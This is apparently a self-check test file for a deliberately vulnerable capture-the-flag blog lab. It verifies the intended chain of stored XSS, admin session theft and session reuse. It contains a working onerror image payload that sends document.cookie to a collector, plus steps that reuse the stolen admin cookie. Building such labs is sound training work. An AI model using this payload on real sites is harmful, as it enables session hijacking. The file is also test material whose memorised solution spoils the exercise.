// Self-check: naive filter, stored payload, raw admin render, live moderator
// bot (jsdom) leaking the admin session, and reuse of that session -> impact.
import assert from "node:assert/strict";
import { createBlogServer } from "../app/server.js";

const FLAG = "RP{beach-blog_k1_selftest}";
const events = [];
const srv = createBlogServer({
  getFlag: () => FLAG,
  emitEvent: async (event, evidence) => (events.push({ event, evidence }), { ok: true, status: 200 }),
});
await new Promise((r) => srv.listen(0, "127.0.0.1", r));
const base = `http://127.0.0.1:${srv.address().port}`;
const req = (p, o = {}) => fetch(base + p, { redirect: "manual", ...o });
const comment = (body) =>
  req("/post/1/comments", { method: "POST", headers: { "content-type": "application/x-www-form-urlencoded" }, body: new URLSearchParams({ author: "mallory", body }).toString() });
const bin = async () => (await (await req("/collector")).text());

try {
  assert.equal((await req("/health")).status, 200);

  // admin pages are not reachable anonymously
  assert.equal((await req("/admin/review")).status, 302);
  assert.equal((await req("/admin")).status, 302);

  // naive filter strips <script> ...
  await comment(`<script>alert(1)</script>hello`);
  const bare = await (await req("/admin/review", { headers: { cookie: `admin_session=${FLAG}` } })).text();
  assert.ok(!/<script>alert/i.test(bare));
  // ... but an event-handler vector is stored verbatim and rendered RAW in the review queue
  await comment(`<img src=x onerror="fetch('/collect?c='+encodeURIComponent(document.cookie))">`);
  const queue = await (await req("/admin/review", { headers: { cookie: `admin_session=${FLAG}` } })).text();
  assert.ok(queue.includes(`<img src=x onerror=`), "review queue must render the stored payload raw");
  // public page never shows pending comments, and escapes after review
  assert.ok(!(await (await req("/post/1")).text()).includes("mallory"));

  // live moderator bot: payload executes with the admin session
  let botRan = false;
  try {
    const { reviewQueue } = await import("../bot/bot.js");
    const r = await reviewQueue({ blogUrl: base, session: FLAG, dwellMs: 600 });
    assert.equal(r.ok, true);
    assert.ok((await bin()).includes(`admin_session=${FLAG}`), "bot did not leak the admin session");
    botRan = true;
    // queue is now reviewed; payload no longer in the pending list
    const after = await (await req("/admin/review", { headers: { cookie: `admin_session=${FLAG}` } })).text();
    assert.ok(!after.includes("onerror"));
    // approved comment is escaped on the public page
    const pub = await (await req("/post/1")).text();
    assert.ok(pub.includes("&lt;img src=x onerror="));
  } catch (e) {
    if (e && e.code === "ERR_MODULE_NOT_FOUND") console.log("  (jsdom not installed — run `npm install` in bot/ for the live bot check)");
    else throw e;
  }

  // impact: using the stolen session
  assert.equal(events.length, 0);
  const admin = await req("/admin", { headers: { cookie: `admin_session=${FLAG}` } });
  assert.equal(admin.status, 200);
  assert.match(await admin.text(), /Starfish Island Gateway/);
  assert.equal(events.filter((e) => e.event === "impact.proven").length, 1);

  console.log(`OK: beach-blog self-check passed${botRan ? " (incl. live bot)" : ""}`);
} finally {
  srv.close();
}
